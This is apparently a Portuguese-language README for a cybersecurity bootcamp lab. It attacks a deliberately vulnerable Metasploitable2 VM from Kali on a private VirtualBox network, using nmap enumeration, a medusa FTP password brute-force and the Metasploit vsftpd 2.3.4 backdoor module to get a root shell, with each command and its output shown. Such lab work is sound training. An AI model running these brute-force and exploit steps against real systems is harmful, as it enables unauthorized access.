# dio-lab-metasploitable
<b>Laboratório de Kali Linux e Metasploitable2 para o Bootcamp de Cibersegurança do Santander.</b>

<b>Objetivos</b>
<ul><li>Enumerar serviços exploráveis
  <li>Comprometer serviços por ataque de força bruta de senhas</li>
  <li>Usar módulos do Metasploit para obtenção de acesso privilegiado</li>
</ul>

<b>Passo 1: Configuração das Máquinas do Laboratório (VMs no VirtualBox OSE)
</b>
<pre>Atacante: Kali Linux - 192.168.56.101
Vítima: Metasploitable 2 - 192.168.56.102</pre>

<b>Passo 2: Verificação de Conectividade</b>
<pre>
# ping -c 4 192.168.56.102
PING 192.168.56.102 (192.168.56.102) 56(84) bytes of data.
64 bytes from 192.168.56.102: icmp_seq=1 ttl=64 time=1.12 ms
64 bytes from 192.168.56.102: icmp_seq=2 ttl=64 time=0.659 ms
64 bytes from 192.168.56.102: icmp_seq=3 ttl=64 time=1.05 ms
64 bytes from 192.168.56.102: icmp_seq=4 ttl=64 time=2.23 ms

--- 192.168.56.102 ping statistics ---
4 packets transmitted, 4 received, 0% packet loss, time 3006ms
rtt min/avg/max/mdev = 0.659/1.266/2.229/0.583 ms
</pre>

<b>Passo 3: Enumeração de Serviços e Versões</b>
<pre>
# nmap -sV -Pn 192.168.56.102
Starting Nmap 7.94 ( https://nmap.org ) at 2025-12-16 13:55 UTC
Nmap scan report for 192.168.56.102
Host is up (0.0012s latency).
Not shown: 977 closed tcp ports (reset)
PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         vsftpd 2.3.4
22/tcp   open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
23/tcp   open  telnet      Linux telnetd
25/tcp   open  smtp        Postfix smtpd
53/tcp   open  domain      ISC BIND 9.4.2
80/tcp   open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
111/tcp  open  rpcbind     2 (RPC #100000)
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
512/tcp  open  exec        netkit-rsh rexecd
513/tcp  open  login       OpenBSD or Solaris rlogind
514/tcp  open  shell       Netkit rshd
1099/tcp open  java-rmi    GNU Classpath grmiregistry
1524/tcp open  bindshell   Metasploitable root shell
2049/tcp open  nfs         2-4 (RPC #100003)
2121/tcp open  ftp         ProFTPD 1.3.1
3306/tcp open  mysql       MySQL 5.0.51a-3ubuntu5
5432/tcp open  postgresql  PostgreSQL DB 8.3.0 - 8.3.7
5900/tcp open  vnc         VNC (protocol 3.3)
6000/tcp open  X11         (access denied)
6667/tcp open  irc         UnrealIRCd
8009/tcp open  ajp13       Apache Jserv (Protocol v1.3)
8180/tcp open  http        Apache Tomcat/Coyote JSP engine 1.1
MAC Address: 08:00:27:64:4D:37 (Oracle VirtualBox virtual NIC)
Service Info: Hosts:  metasploitable.localdomain, irc.Metasploitable.LAN; OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 26.06 seconds
</pre>

<b>Passo 4: Criar listas de credenciais (usuários e senhas)</b>
<pre>
# more users.txt pass.txt
::::::::::::::
users.txt
::::::::::::::
user
msfadmin
admin
root
::::::::::::::
pass.txt
::::::::::::::
123456
password
qwerty
msfadmin
</pre>

<b>Passo 5: Tentar encontrar credenciais para o serviço FTP</b>
<pre># medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp -t 6 | grep SUCCESS
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
</pre>

<b>Passo 6: Testar a viabilidade da credencial detectada (porém, isso nos dá apenas acesso ao serviço, sem elevação de privilégios)</b>
<pre># ftp 192.168.56.102
Connected to 192.168.56.102.
220 (vsFTPd 2.3.4)
Name (192.168.56.102:root): msfadmin
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> pwd
Remote directory: /home/msfadmin
ftp> 
</pre>

<b>Passo 7: Aparentemente a versão do vsftpd instalada é vulnerável a um ataque de <i>backdoor</i> com Metasploit. Vamos verificar as opções de exploração disponíveis</b>
<pre># msfconsole
                                                  
     ,           ,
    /             \
   ((__---,,,---__))
      (_) O O (_)_________
         \ _ /            |\
          o_o \   M S F   | \
               \   _____  |  *
                |||   WW|||
                |||     |||


       =[ metasploit v6.3.27-dev                          ]
+ -- --=[ 2335 exploits - 1220 auxiliary - 413 post       ]
+ -- --=[ 1383 payloads - 46 encoders - 11 nops           ]
+ -- --=[ 9 evasion                                       ]

Metasploit tip: Use the analyze command to suggest 
runnable modules for hosts
Metasploit Documentation: https://docs.metasploit.com/

msf6 > search vsftpd

Matching Modules
================

   #  Name                                  Disclosure Date  Rank       Check  Description
   -  ----                                  ---------------  ----       -----  -----------
   0  auxiliary/dos/ftp/vsftpd_232          2011-02-03       normal     Yes    VSFTPD 2.3.2 Denial of Service
   1  exploit/unix/ftp/vsftpd_234_backdoor  2011-07-03       excellent  No     VSFTPD v2.3.4 Backdoor Command Execution


Interact with a module by name or index. For example info 1, use 1 or use exploit/unix/ftp/vsftpd_234_backdoor </pre>

<b>Passo 8: Vamos testar o módulo, configurando seus parâmetros (RHOSTS e RPORT)</B>
<PRE>msf6 > use 1
[*] No payload configured, defaulting to cmd/unix/interact
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > set RHOSTS 192.168.56.102
RHOSTS => 192.168.56.102
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > set RPORT 21
RPORT => 21
msf6 exploit(unix/ftp/vsftpd_234_backdoor) > exploit

[*] 192.168.56.102:21 - Banner: 220 (vsFTPd 2.3.4)
[*] 192.168.56.102:21 - USER: 331 Please specify the password.
[+] 192.168.56.102:21 - Backdoor service has been spawned, handling...
[+] 192.168.56.102:21 - UID: uid=0(root) gid=0(root)
[*] Found shell.
[*] Command shell session 1 opened (192.168.56.101:46201 -> 192.168.56.102:6200) at 2025-12-16 14:33:41 +0000

pwd
/
whoami
root
</PRE>

<B>Passo 9: BAHAHAHAHAHAHAHAH WE ARE ROOT</B>
